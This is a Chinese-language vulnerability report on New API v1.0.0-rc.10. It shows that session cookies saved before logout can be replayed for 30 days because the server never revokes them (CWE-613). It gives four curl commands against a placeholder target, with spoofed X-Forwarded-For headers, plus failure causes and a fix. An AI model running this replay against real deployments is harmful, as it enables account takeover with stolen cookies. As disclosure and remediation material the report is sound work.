# New API v1.0.0-rc.10：登出后会话 Cookie 无服务端吊销（30 天内可重放，CWE-613）

## 漏洞本质
New API 用 gin-contrib/sessions 的 **纯客户端签名 Cookie** 存放登录会话（服务端不保存任何会话状态）。
`GET /api/user/logout`（rc.10 源码 controller/user.go:121）仅执行 `session.Clear()+session.Save()`，
即只给浏览器下发一个清空后的新 Cookie，**服务端没有任何会话表/吊销机制**。
因此：登出前被备份或窃取的旧 `session` Cookie，在 `Max-Age=2592000`（30 天）内重放，
服务端仍接受为有效登录态（CWE-613 insufficient session expiration）。

注意：会话 Cookie 是 HttpOnly + SameSite=Strict，前端 JS 读不到，利用前提是先通过
其它渠道（日志/代理/同步备份/网络截获）拿到 Cookie 原值；不构成提权（role 不变）。

## 前置条件
- 目标运行 New API（实测版本 v1.0.0-rc.10，`X-New-Api-Version` 响应头可确认），`/api/*` 可达。
- 拥有一个有效登录会话即可，自注册账号就够（本次测试账号凭据已脱敏 <REDACTED>，uid=304）。

## 复现四步（curl --noproxy '*' 直连，按序执行）

### 1) 登录并保存 Cookie
```bash
curl -sk --noproxy '*' -c /tmp/na.jar -X POST 'http://TARGET:3000/api/user/login' \
  -H 'Content-Type: application/json' -H 'X-Forwarded-For: 172.16.1.2' \
  --data '{"username":"<REDACTED>","password":"<REDACTED>"}'
```
判据：HTTP 200 + `{"data":{"id":304,...,"success":true}}`；
`/tmp/na.jar` 里拿到 `session=MTc...`（Set-Cookie 带 `Max-Age=2592000; HttpOnly; SameSite=Strict`）。

### 2) 确认该 Cookie 当前有效（基线）
```bash
curl -sk --noproxy '*' -b /tmp/na.jar -H 'New-Api-User: 304' \
  -H 'X-Forwarded-For: 172.16.3.4' 'http://TARGET:3000/api/user/self'
```
判据：HTTP 200 + `{"data":{"id":304,"username":...,"role":1,...,"success":true}}`。

### 3) 备份登出前 Cookie，然后登出
```bash
cp /tmp/na.jar /tmp/na.jar.pre-logout
curl -sk --noproxy '*' -b /tmp/na.jar -c /tmp/na.jar -H 'New-Api-User: 304' \
  -H 'X-Forwarded-For: 172.16.61.61' 'http://TARGET:3000/api/user/logout'
```
判据：HTTP 200 + `{"message":"","success":true}`，且响应 `Set-Cookie: session=<清空后的新值>`（客户端登出动作成立）。

### 4) 关键判定：用【登出前】的旧 Cookie 重放
```bash
curl -sk --noproxy '*' -b /tmp/na.jar.pre-logout -H 'New-Api-User: 304' \
  -H 'X-Forwarded-For: 172.16.61.61' 'http://TARGET:3000/api/user/self'
```
**判定成立的唯一判据**：仍返回 HTTP 200 + 完整用户数据（id=304）⇒ 服务端未吊销旧会话。
若返回 401/未认证 ⇒ 目标已改用服务端会话存储或登出吊销，本条不适用。

## 失败时的常见原因
- 重放时**没带 `New-Api-User: <uid>` 头**（或值与 Cookie 内 uid 不一致）→ 接口拒绝；该头必须与会话用户 id 一致，这是 New API 的固定校验，不是漏洞点。
- 用了第 3 步登出响应**新下发的空 Cookie** 而不是登出前的原值 → 必然无效；判定前务必 `cp` 备份登出前的 jar。
- 走了本机 HTTP 代理污染结论 → 一律 `--noproxy '*'` 直连。
- 版本差异：若目标为更高版本且已改服务端会话存储/登出吊销，则第 4 步返回未认证，属已修复。

## 与相邻条目的边界（同靶标，勿混淆）
- 本条 = **登录会话 Cookie** 层面：logout 后旧 `session` Cookie 可重放（本条）。
- id=542（CVE-2026-82909）= **API 令牌**（sk-…）层面：已禁用令牌仍可在 `/api/usage/token/` 读元数据。两者机制与入口不同，可分别独立判定。

## 修复方向
服务端维护会话版本号/会话表并在 logout 与改密时吊销；或缩短 MaxAge 并在敏感操作后轮换签名密钥。
